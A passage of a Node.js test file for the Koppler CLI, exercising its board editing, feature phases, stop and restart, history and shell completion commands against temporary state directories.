  assert.equal(r.code, 3, r.out);
  assert.match(r.out, new RegExp(`Left for the agent:[\\s\\S]*A -> local B: point it at http://localhost:${leftB}\\b`));
  // The caller waits for its cable: started now it would call the deployed B, and need a restart after the edit.
  assert.match(r.out, /A is not started until then/);
  assert.doesNotMatch(r.out, /started a /);
  assert.deepEqual(Object.keys(JSON.parse(fs.readFileSync(path.join(dir, 'live.json'), 'utf8')).nodes).sort(), ['b']);
  assert.doesNotMatch(fs.readFileSync(path.join(dir, 'history.jsonl'), 'utf8'), /"event":"done"/);
  // The agent makes the change and logs it: the same run then starts the caller and is done, with nothing left.
  const logged = fs.existsSync(path.join(dir, 'actions.json'))
    ? JSON.parse(fs.readFileSync(path.join(dir, 'actions.json'), 'utf8'))
    : [];
  const edit = {
    kind: 'edit',
    app: 'a',
    file: path.join(dir, 'client.js'),
    before: 'const B = "https://b.acme.test";',
    after: `const B = "http://localhost:${leftB}"; // koppler: do not commit`,
  };
  fs.writeFileSync(path.join(dir, 'actions.json'), JSON.stringify([...logged, edit]));
  const again = koppler('up', '--run', 'run000011');
  assert.equal(again.code, 0, again.out);
  assert.match(again.out, /started a /);
  assert.doesNotMatch(again.out, /Left for the agent/);
  assert.deepEqual(Object.keys(JSON.parse(fs.readFileSync(path.join(dir, 'live.json'), 'utf8')).nodes).sort(), [
    'a',
    'b',
  ]);
  assert.match(fs.readFileSync(path.join(dir, 'history.jsonl'), 'utf8'), /"event":"done"/);
  koppler('stop', '--all', '--yes');
});

test('stop --all: everything Koppler runs except the canvas, which stops with canvas stop.', async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-stopapps-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  cleanups.push(() =>
    spawnSync(
      'node',
      [path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs'), 'stop', 'canvas'],
      { env },
    ),
  );
  const koppler = (...args) => {
    const r = spawnSync(
      'node',
      [path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs'), ...args],
      { encoding: 'utf8', env },
    );
    return (r.stdout + r.stderr).trim();
  };
  koppler('run', 'canvas', '--', 'sleep', '30');
  koppler('run', 'api', '--', 'sleep', '30');
  koppler('run', 'tunnel-db-5432', '--', 'sleep', '30');
  const out = koppler('stop', '--all', '--yes');
  assert.match(out, /api: stopped/);
  assert.match(out, /tunnel-db-5432: stopped/);
  assert.doesNotMatch(out, /canvas/);
  assert.match(koppler('status'), /canvas\s+running/);
  assert.match(koppler('stop', '--apps'), /usage: koppler stop <name\.\.\.> \| --all/);
  // Not a run, so the history gets a note: afterwards it still says why nothing runs.
  assert.match(koppler('history'), /apps stopped, changes kept: (api, tunnel-db-5432|tunnel-db-5432, api)/);
  assert.match(koppler('canvas', 'stop'), /canvas: stopped/);
  assert.equal(koppler('plan'), 'No Send is waiting to be applied.');
});

test('An action that is not one of the secrets commands gets the usage line, also when it is named like a built-in property.', async () => {
  const { spawnSync } = await import('node:child_process');
  const path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  for (const action of ['constructor', 'toString', 'bogus']) {
    const r = spawnSync('node', [entry, 'secret', action], { encoding: 'utf8' });
    assert.equal(r.status, 2, `${action}: ${r.stderr}`);
    assert.match(r.stderr, /^koppler: usage: koppler secret /, action);
  }
});

test('A command that does not exist is unknown, also when it is named like a built-in property.', async () => {
  const { spawnSync } = await import('node:child_process');
  const path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const koppler = (...args) => spawnSync('node', [entry, ...args], { encoding: 'utf8' });
  for (const name of ['constructor', 'toString', '__proto__']) {
    assert.match(koppler(name).stderr, new RegExp(`^koppler: unknown command "${name}"`), name);
    assert.equal(koppler(name, '--help').status, 2, name);
    const help = koppler('help', name);
    assert.equal(help.status, 2, name);
    assert.match(help.stderr, /^koppler: usage: no command /, name);
  }
});

test("A command's help gives each way to call it a line of its own, also asked from a subcommand.", async () => {
  const { spawnSync } = await import('node:child_process');
  const path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const help = spawnSync('node', [entry, 'listen', 'stop', '--help'], { encoding: 'utf8' }).stdout;
  assert.match(help, /^usage:\n {2}koppler listen take +connect this session/);
  assert.match(help, /\n {2}koppler listen stop +disconnect/);
});

test('A board is changed from the terminal: kept at once, queued for an open canvas, and what it does not touch stays.', async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-board-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const koppler = (...args) => {
    const r = spawnSync('node', [entry, ...args], { encoding: 'utf8', env });
    return { out: (r.stdout + r.stderr).trim(), code: r.status };
  };
  const write = (name, value) => fs.writeFileSync(path.join(dir, `${name}.json`), JSON.stringify(value));
  const read = name => JSON.parse(fs.readFileSync(path.join(dir, `${name}.json`), 'utf8'));
  const acme = {
    name: 'Acme',
    envs: ['qa'],
    apps: {
      web: { name: 'Web' },
      orders: { name: 'Orders' },
      pay: { name: 'Pay' },
      bank: { name: 'Bank', outside: 'hosted' },
    },
    presets: [{ name: 'Team', nodes: { web: { run: 'cli' } }, edges: [] }],
  };
  // The stack in use is a file: its team boards are kept there.
  fs.mkdirSync(path.join(dir, 'stack'));
  fs.writeFileSync(path.join(dir, 'stack', 'stack.json'), JSON.stringify(acme));
  write('config', { stack: path.join(dir, 'stack') });
  const team = () => JSON.parse(fs.readFileSync(path.join(dir, 'stack', 'stack.json'), 'utf8')).presets;
  write('registry', { ...acme, source: path.join(dir, 'stack', 'stack.json') });
  write('local', { apps: { web: { path: '/w' }, orders: { path: '/o' }, pay: { path: '/p' } } });
  const mine = {
    name: 'Shop',
    version: 1,
    nodes: { web: { run: 'cli', note: 'old' }, pay: { run: 'ide' } },
    edges: [{ from: 'web', to: 'pay' }],
    layout: { nodes: { web: { x: 0, y: 0 }, pay: { x: 400, y: 100 } }, sides: { 'web>pay': ['right', 'left'] } },
  };
  write('state', { preset: 'Shop', presets: [mine], nodes: { web: { x: 0, y: 0 } } });

  const done = koppler(
    'board',
    'edit',
    'shop',
    '--add',
    'orders',
    '--remove',
    'pay',
    '--cable',
    'web:orders',
    '--branch',
    'web=feature/x',
    '--note',
    'web=',
  );
  assert.equal(done.code, 0, done.out);
  assert.match(
    done.out,
    /CHANGED Shop: added Orders; removed Pay; cabled Web to Orders; Web on feature\/x; no note on Web/,
  );
  const [shop] = read('state').presets;
  assert.deepEqual(shop.nodes, { web: { run: 'cli', branch: 'feature/x' }, orders: { run: 'cli' } });
  assert.deepEqual(shop.edges, [{ from: 'web', to: 'orders' }]);
  // The card already there keeps its place; the new one goes to the right of the others.
  assert.deepEqual(shop.layout.nodes, { web: { x: 0, y: 0 }, orders: { x: 340, y: 0 } });
  assert.deepEqual(shop.layout.sides, {});
  assert.deepEqual(read('state').nodes, { web: { x: 0, y: 0 } });
  const [queued] = read('board-edits').edits;
  assert.equal(queued.board, 'Shop');
  assert.deepEqual(queued.edit.add, ['orders']);

  // A team board is changed where it is kept, in the stack, and queued for an open canvas too: no copy of the user's.
  const shared = koppler('board', 'edit', 'Team', '--add', 'orders');
  assert.equal(shared.code, 0, shared.out);
  assert.deepEqual(
    read('state').presets.map(one => one.name),
    ['Shop'],
  );
  assert.deepEqual(Object.keys(team()[0].nodes), ['web', 'orders']);
  assert.deepEqual(Object.keys(read('registry').presets[0].nodes), ['web', 'orders']);
  assert.equal(read('board-edits').edits.length, 2);

  // What cannot be done is refused, and nothing is kept.
  const before = fs.readFileSync(path.join(dir, 'state.json'), 'utf8');
  assert.match(koppler('board', 'edit', 'Nope', '--add', 'web').out, /no board called Nope/);
  assert.match(koppler('board', 'edit', 'Shop', '--add', 'bank').out, /Bank does not run on this Mac/);
  assert.match(koppler('board', 'edit', 'Shop', '--add', 'ghost').out, /ghost is not an app in the stack/);
  assert.match(koppler('board', 'edit', 'Shop', '--cable', 'web:pay').out, /pay is not on Shop/);
  assert.match(koppler('board', 'edit', 'Shop', '--branch', 'web').out, /expected <app>=<value>/);
  assert.match(koppler('board', 'edit', 'Shop', '--add', 'orders').out, /Nothing to change on Shop/);
  assert.match(koppler('board', 'Shop').out, /usage: koppler board new/);
  assert.match(koppler('board', 'new', 'shop', '--add', 'web').out, /a board called Shop already exists/);
  assert.equal(fs.readFileSync(path.join(dir, 'state.json'), 'utf8'), before);

  // A board of its own, made from the terminal, with its apps and cables; an open canvas makes it too.
  const made = koppler('board', 'new', 'Orders work', '--add', 'web,orders', '--cable', 'web:orders');
  assert.equal(made.code, 0, made.out);
  assert.match(made.out, /MADE Orders work: added Web, Orders; cabled Web to Orders/);
  const work = read('state').presets.find(one => one.name === 'Orders work');
  assert.deepEqual(Object.keys(work.nodes), ['web', 'orders']);
  assert.deepEqual(work.edges, [{ from: 'web', to: 'orders' }]);
  assert.equal(read('board-edits').edits.at(-1).create, true);
  assert.equal(koppler('board', 'new', 'Empty one').code, 0);
  // Arranged: the saved places go, so the canvas lays the board out when it opens it, or at once when it is on screen.
  const tidy = koppler('board', 'edit', 'Shop', '--add', 'pay', '--arrange');
  assert.equal(tidy.code, 0, tidy.out);
  assert.match(tidy.out, /CHANGED Shop: added Pay; arranged/);
  assert.equal(read('state').presets.find(one => one.name === 'Shop').layout, undefined);
  assert.equal(read('board-edits').edits.at(-1).edit.arrange, true);
  assert.deepEqual(read('state').presets.find(one => one.name === 'Empty one').nodes, {});
  // Deleted: a board goes to Recently deleted, queued for an open canvas.
  const gone = koppler('board', 'delete', 'empty ONE');
  assert.equal(gone.code, 0, gone.out);
  assert.match(gone.out, /DELETED Empty one; Recently deleted/);
  assert.equal(
    read('state').presets.some(one => one.name === 'Empty one'),
    false,
  );
  assert.equal(read('state').trash[0].name, 'Empty one');
  assert.ok(read('state').trash[0].deleted);
  assert.deepEqual(
    [read('board-edits').edits.at(-1).board, read('board-edits').edits.at(-1).delete],
    ['Empty one', true],
  );
  // A team board leaves the stack.
  assert.equal(koppler('board', 'delete', 'Team').code, 0);
  assert.deepEqual(team(), []);
  assert.equal(read('state').trash[0].name, 'Team');
  assert.match(koppler('board', 'delete', 'Team').out, /no board called Team/);
  assert.match(koppler('board', 'delete', 'Nope').out, /no board called Nope/);
  fs.rmSync(dir, { recursive: true });
});

test('Areas from the terminal: each board lists with its area, --area keeps one area, and a board takes an area by hand or from its apps.', async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-areas-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const koppler = (...args) => {
    const r = spawnSync('node', [entry, ...args], { encoding: 'utf8', env });
    return { out: (r.stdout + r.stderr).trim(), code: r.status };
  };
  const write = (name, value) => fs.writeFileSync(path.join(dir, `${name}.json`), JSON.stringify(value));
  const read = name => JSON.parse(fs.readFileSync(path.join(dir, `${name}.json`), 'utf8'));
  write('registry', {
    name: 'Acme',
    envs: ['qa'],
    areas: { payments: { name: 'Payments' }, shipping: { name: 'Shipping' } },
    apps: {
      web: { name: 'Web' },
      pay: { name: 'Pay', areas: ['payments'] },
      ship: { name: 'Ship', areas: ['shipping'] },
    },
    presets: [
      { name: 'Checkout', nodes: { web: { run: 'cli' }, pay: { run: 'cli' } }, edges: [] },
      { name: 'Smoke test', nodes: { web: { run: 'cli' } }, edges: [] },
    ],
  });
  write('local', { apps: { web: { path: '/w' }, pay: { path: '/p' }, ship: { path: '/s' } } });
  write('state', { presets: [{ name: 'Carrier timeouts', version: 1, nodes: { ship: { run: 'cli' } }, edges: [] }] });

  const all = koppler('use', '--boards');
  assert.equal(all.code, 0, all.out);
  assert.equal(
    all.out,
    'Checkout  (team board, Payments)\nSmoke test  (team board)\nCarrier timeouts  (your board, Shipping)',
  );
  assert.equal(koppler('use', '--boards', '--area', 'shipping').out, 'Carrier timeouts  (your board, Shipping)');
  assert.deepEqual(JSON.parse(koppler('use', '--boards', '--area', 'payments', '--json').out), [
    { name: 'Checkout', from: 'team', area: 'payments', areaBy: 'apps' },
  ]);
  assert.match(
    koppler('use', '--boards', '--area', 'billing').out,
    /--area needs one of the stack's areas: payments, shipping/,
  );

  // Set by hand, it stays whatever its apps are; auto takes it from its apps again.
  const set = koppler('board', 'edit', 'Carrier timeouts', '--area', 'payments');
  assert.equal(set.code, 0, set.out);
  assert.match(set.out, /CHANGED Carrier timeouts: set its area to payments/);
  assert.equal(read('state').presets[0].area, 'payments');
  assert.match(koppler('use', '--boards').out, /Carrier timeouts {2}\(your board, Payments \(set by hand\)\)/);
  assert.match(koppler('board', 'edit', 'Carrier timeouts', '--area', 'auto').out, /took its area from its apps/);
  assert.equal(read('state').presets[0].area, undefined);
  assert.match(
    koppler('board', 'edit', 'Carrier timeouts', '--area', 'billing').out,
    /billing is not an area of the stack: payments, shipping/,
  );
  assert.match(koppler('board', 'edit', 'Carrier timeouts', '--area').out, /--area needs an area, or auto/);
  assert.match(
    koppler('use', '--area', 'payments').out,
    /--area lists the boards of one area: koppler use --boards --area <area>/,
  );
  fs.rmSync(dir, { recursive: true });
});

test('A feature board from the terminal: its request, phases and steps; the agent proposes steps, and a card the stack lacks is refused.', async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-feature-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const koppler = (...args) => {
    const r = spawnSync('node', [entry, ...args], { encoding: 'utf8', env });
    return { out: (r.stdout + r.stderr).trim(), code: r.status };
  };
  const write = (name, value) => fs.writeFileSync(path.join(dir, `${name}.json`), JSON.stringify(value));
  const read = name => JSON.parse(fs.readFileSync(path.join(dir, `${name}.json`), 'utf8'));
  write('registry', {
    name: 'Acme',
    envs: ['qa'],
    apps: { web: { name: 'Web', consumes: { orders: {} } }, orders: { name: 'Orders', publishes: { events: {} } } },
    queues: { events: { name: 'Events', type: 'sqs' } },
  });
  write('local', { apps: {} });
  write('state', {});

  const made = koppler(
    'board',
    'new',
    'Pay',
    '--request',
    'Customers pay',
    '--phase',
    'Order',
    '--step',
    'web:orders=Sends it',
    '--step',
    'orders:queue:events',
  );
  assert.equal(made.code, 0, made.out);
  assert.match(
    made.out,
    /MADE Pay: set the request; added the phase Order; added the steps Web to Orders, Orders to Events/,
  );
  const pay = () => read('state').presets.find(one => one.name === 'Pay');
  assert.deepEqual(pay().nodes, {});
  assert.deepEqual(pay().feature, {
    request: 'Customers pay',
    cards: [],
    phases: [
      {
        name: 'Order',
        steps: [
          { from: 'web', to: 'orders', kind: 'call', note: 'Sends it' },
          { from: 'orders', to: 'queue:events', kind: 'publish' },
        ],
      },
    ],
  });

  // Taken off and added in one call, a step is replaced where it was.
  const replaced = koppler('board', 'edit', 'Pay', '--unstep', 'web:orders', '--step', 'web:orders=Sends the order');
  assert.equal(replaced.code, 0, replaced.out);
  assert.match(replaced.out, /CHANGED Pay: replaced the step Web to Orders$/m);
  assert.deepEqual(pay().feature.phases[0].steps, [
    { from: 'web', to: 'orders', kind: 'call', note: 'Sends the order' },
    { from: 'orders', to: 'queue:events', kind: 'publish' },
  ]);

  // A link can be a step in several phases, each with its own note; one already a step in its phase is kept, and said so.
  const again = koppler('board', 'edit', 'Pay', '--phase', 'Refund', '--step', 'web:orders=Refunds it');
  assert.equal(again.code, 0, again.out);
  assert.match(again.out, /CHANGED Pay: added the phase Refund; added the step Web to Orders$/m);
  const kept = koppler('board', 'edit', 'Pay', '--phase', 'Refund', '--step', 'web:orders=Refunds it twice');
  assert.match(kept.out, /^Nothing to change on Pay: kept Web to Orders in Refund: it is a step there already\.$/m);
  assert.deepEqual(
    pay().feature.phases.map(phase => phase.steps.map(step => step.note)),
    [['Sends the order', undefined], ['Refunds it']],
  );
  // Taken off one phase only, then the phase itself; a phase the board lacks is refused.
  const unstepped = koppler('board', 'edit', 'Pay', '--unstep', 'Refund:web:orders');
  assert.match(unstepped.out, /CHANGED Pay: took off the step Web to Orders in Refund$/m);
  assert.deepEqual(
    pay().feature.phases.map(phase => phase.steps.length),
    [2, 0],
  );
  assert.match(
    koppler('board', 'edit', 'Pay', '--rename-phase', 'Refund=Refunds').out,
    /renamed the phase Refund to Refunds$/m,
  );
  assert.match(koppler('board', 'edit', 'Pay', '--drop-phase', 'Refunds').out, /took off the phase Refunds$/m);
  assert.deepEqual(
    pay().feature.phases.map(phase => phase.name),
    ['Order'],
  );
  const missing = koppler('board', 'edit', 'Pay', '--drop-phase', 'Ghost');
  assert.notEqual(missing.code, 0);
  assert.match(missing.out, /Pay has no phase called Ghost: its phases are Order/);

  const proposed = koppler(
    'board',
    'edit',
    'Pay',
    '--phase',
    'Settle',
    '--propose-step',
    'queue:events:web=Reads it',
    '--unstep',
    'web:orders',
  );
  assert.equal(proposed.code, 0, proposed.out);
  assert.deepEqual(
    pay().feature.phases.map(phase => phase.steps),
    [
      [{ from: 'orders', to: 'queue:events', kind: 'publish' }],
      [{ from: 'queue:events', to: 'web', kind: 'read', note: 'Reads it', proposed: true }],
    ],
  );
  assert.match(koppler('board', 'edit', 'Pay', '--step', 'web:ghost').out, /ghost is not in the stack/);
  assert.match(koppler('board', 'edit', 'Pay', '--step', 'web').out, /expected <from>:<to>/);

  // What a step says: one plain sentence and labelled values, on a step already there; the same label again adds an item.
  const said = koppler(
    'board',
    'edit',
    'Pay',
    '--phase',
    'Settle',
    '--summary',
    'queue:events:web=Shows the order as paid.',
    '--value',
    'queue:events:web=Queue=order-events-qa',
    '--value',
    'queue:events:web=Queue=order-events-prod',
  );
  assert.equal(said.code, 0, said.out);
  assert.match(said.out, /CHANGED Pay: gave Events to Web a summary and 1 value$/m);
  assert.deepEqual(pay().feature.phases[1].steps[0], {
    from: 'queue:events',
    to: 'web',
    kind: 'read',
    summary: 'Shows the order as paid.',
    values: [{ label: 'Queue', items: ['order-events-qa', 'order-events-prod'] }],
    note: 'Reads it',
    proposed: true,
  });
  const wordy = koppler(
    'board',
    'edit',
    'Pay',
    '--summary',
    'orders:queue:events=OrderService.Publish sends OrderPaid; the queue fans it out.',
  );
  assert.notEqual(wordy.code, 0);
  assert.match(
    wordy.out,
    /the summary of orders > queue:events has 2 sentences and code names \(OrderService\.Publish\)\.\nWrite it as one sentence of at most 20 words, with no code names\./,
  );
  assert.match(
    koppler('board', 'edit', 'Pay', '--summary', 'web:orders=Sends the order.').out,
    /web > orders is not a step of Pay: add it with --step/,
  );
  assert.match(koppler('board', 'edit', 'Pay', '--value', 'orders:queue:events=Two words=x').out, /the label one word/);
  // Proposed for a step already written: it waits beside the step, which keeps what it says.
  const offered = koppler(
    'board',
    'edit',
    'Pay',
    '--propose-summary',
    'orders:queue:events=Says the order is paid.',
    '--propose-value',
    'orders:queue:events=Queue=order-events',
  );
  assert.equal(offered.code, 0, offered.out);
  assert.match(offered.out, /CHANGED Pay: proposed for Orders to Events a summary and 1 value$/m);
  assert.deepEqual(pay().feature.phases[0].steps[0], {
    from: 'orders',
    to: 'queue:events',
    kind: 'publish',
    proposal: { summary: 'Says the order is paid.', values: [{ label: 'Queue', items: ['order-events'] }] },
  });
  assert.match(
    koppler('board', 'edit', 'Pay', '--propose-summary', 'orders:queue:events=Calls OrderService.Publish.').out,
    /code names \(OrderService\.Publish\)\./,
  );
  assert.match(
    koppler('board', 'edit', 'Pay', '--step', `web:orders=${'x'.repeat(4001)}`).out,
    /the note on web > orders has 4001 characters, over 4000: shorten it/,
  );
  fs.rmSync(dir, { recursive: true });
});

test('A request that was no run (filling in settings, an answer) is finished with history done: the agent is no longer at it.', async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-took-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const koppler = (...args) => {
    const r = spawnSync('node', [entry, ...args], { encoding: 'utf8', env });
    return { out: (r.stdout + r.stderr).trim(), code: r.status };
  };
  const listener = path.join(dir, 'listener.json');
  fs.writeFileSync(
    listener,
    JSON.stringify({
      pid: null,
      since: '2026-01-01T00:00:00.000Z',
      busy: new Date().toISOString(),
      session: 'abcd1234',
    }),
  );
  const done = koppler('history', 'done');
  assert.equal(done.code, 0, done.out);
  assert.match(done.out, /The request is finished/);
  const after = JSON.parse(fs.readFileSync(listener, 'utf8'));
  assert.equal(after.busy, undefined);
  assert.equal(after.session, 'abcd1234');
  // Nothing taken and no run waiting, as after listening again first: said so, and no failure.
  const again = koppler('history', 'done');
  assert.equal(again.code, 0, again.out);
  assert.match(again.out, /Nothing is open/);
  fs.rmSync(dir, { recursive: true });
});

test("An app stopped or restarted leaves no steps on its card: the agent's checklist and the run's steps both go.", async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-steps-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  const bin = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  cleanups.push(() => spawnSync('node', [bin, 'stop', '--all', '--yes'], { env }));
  const koppler = (...args) => {
    const r = spawnSync('node', [bin, ...args], { encoding: 'utf8', env });
    return (r.stdout + r.stderr).trim();
  };
  const read = file => JSON.parse(fs.readFileSync(path.join(dir, file), 'utf8'));
  // A run left both: the agent's checklist for api and web, and Koppler's own steps for both.
  const started = () => {
    assert.match(koppler('run', 'api', '--', 'sleep', '30'), /started api/);
    for (const app of ['api', 'web']) koppler('status', 'step', app, 'Start', 'done');
    fs.writeFileSync(
      path.join(dir, 'progress.json'),
      JSON.stringify({
        run: 'r1',
        env: 'qa',
        apps: { api: [{ label: 'Start', state: 'done' }], web: [{ label: 'Start', state: 'done' }] },
      }),
    );
  };
  started();
  assert.match(koppler('stop', 'api'), /api: stopped/);
  assert.equal(read('status.json').apps?.api?.steps, undefined);
  assert.equal(read('progress.json').apps.api, undefined);
  // The others keep theirs.
  assert.equal(read('status.json').apps.web.steps.length, 1);
  assert.equal(read('progress.json').apps.web.length, 1);
  started();
  assert.match(koppler('restart', 'api'), /api/);
  assert.equal(read('status.json').apps?.api?.steps, undefined);
  assert.equal(read('progress.json').apps.api, undefined);
  koppler('stop', 'api');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('Boards made from the terminal at the same time are all kept.', async () => {
  const { spawn } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-boards-'));
  const env = { ...process.env, KOPPLER_STATE: dir, KOPPLER_TEMP: dir, KOPPLER_CONFIG_DIR: dir };
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const write = (name, value) => fs.writeFileSync(path.join(dir, `${name}.json`), JSON.stringify(value));
  write('registry', { name: 'Acme', envs: ['qa'], apps: { web: { name: 'Web' } } });
  write('local', { apps: { web: { path: '/w' } } });
  write('state', { presets: [] });
  const names = Array.from({ length: 8 }, (_, i) => `Board ${String(i)}`);
  const codes = await Promise.all(
    names.map(
      name =>
        new Promise(resolve =>
          spawn('node', [entry, 'board', 'new', name, '--add', 'web'], { env, stdio: 'ignore' }).on('exit', resolve),
        ),
    ),
  );
  assert.deepEqual(
    codes,
    names.map(() => 0),
  );
  const kept = JSON.parse(fs.readFileSync(path.join(dir, 'state.json'), 'utf8')).presets.map(one => one.name);
  assert.deepEqual(kept.sort(), names);
});

test('koppler completion teaches bash and zsh its commands, subcommands and flags', async () => {
  const { spawnSync } = await import('node:child_process');
  const fs = await import('node:fs'),
    os = await import('node:os'),
    path = await import('node:path'),
    { fileURLToPath } = await import('node:url');
  const entry = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'dist', 'koppler.mjs');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'koppler-completion-'));
  const script = shell => {
    const made = spawnSync('node', [entry, 'completion', shell], { encoding: 'utf8' });
    assert.equal(made.status, 0, made.stderr);
    const file = path.join(dir, shell);
    fs.writeFileSync(file, made.stdout);
    return file;
  };
  // What bash offers for the words typed so far, the last one being completed.
  const bash = (...typed) => {
    const words = ['koppler', ...typed].map(word => `'${word}'`).join(' ');
    const run = spawnSync(
      'bash',
      [
        '--norc',
        '-c',
        `source ${script('bash')}; COMP_WORDS=(${words}); COMP_CWORD=${typed.length}; _koppler; echo "\${COMPREPLY[*]}"`,
      ],
      { encoding: 'utf8' },
    );
    assert.equal(run.status, 0, run.stderr);
    return run.stdout.trim().split(' ');
  };
  assert.deepEqual(bash('can'), ['canvas']);
  for (const word of ['new', 'edit', 'share', 'open', 'delete', 'copy', '--add', '--drop-missing'])
    assert.ok(bash('board', '').includes(word), word);
  for (const word of ['merge', 'publish', '--keep', '--prefer', '--apply'])
    assert.ok(bash('stack', '').includes(word), word);
  assert.deepEqual(bash('doctor', '--ap'), ['--approve']);
  // A subcommand is typed once: after it come only the command's flags.
  assert.deepEqual(bash('canvas', 'stop', ''), bash('canvas', '--'));
  assert.deepEqual(bash('completion', 'z'), ['zsh']);
  // zsh reads it, and knows the function once its completion system is on; a machine without zsh (CI on Linux) skips this.
  if (!spawnSync('zsh', ['--version']).error) {
    const zsh = spawnSync(
      'zsh',
      [
        '-fc',
        `autoload -U compinit && compinit -u -d ${path.join(dir, 'zcompdump')} && source ${script('zsh')} && whence -w _koppler`,
      ],
      { encoding: 'utf8' },
    );
    assert.equal(zsh.status, 0, zsh.stderr);
    assert.match(zsh.stdout, /_koppler: function/);
    // Sourced from a ~/.zshrc that never turned the completion system on, it turns it on.
    const bare = spawnSync('zsh', ['-fc', `HOME=${dir}; source ${script('zsh')} && whence -w _koppler`], {
      encoding: 'utf8',
    });
    assert.equal(bare.status, 0, bare.stderr);
  }
  assert.match(
    spawnSync('node', [entry, 'completion', 'tcsh'], { encoding: 'utf8' }).stderr,
    /usage: koppler completion zsh\|bash\|fish/,
  );
  fs.rmSync(dir, { recursive: true, force: true });
});
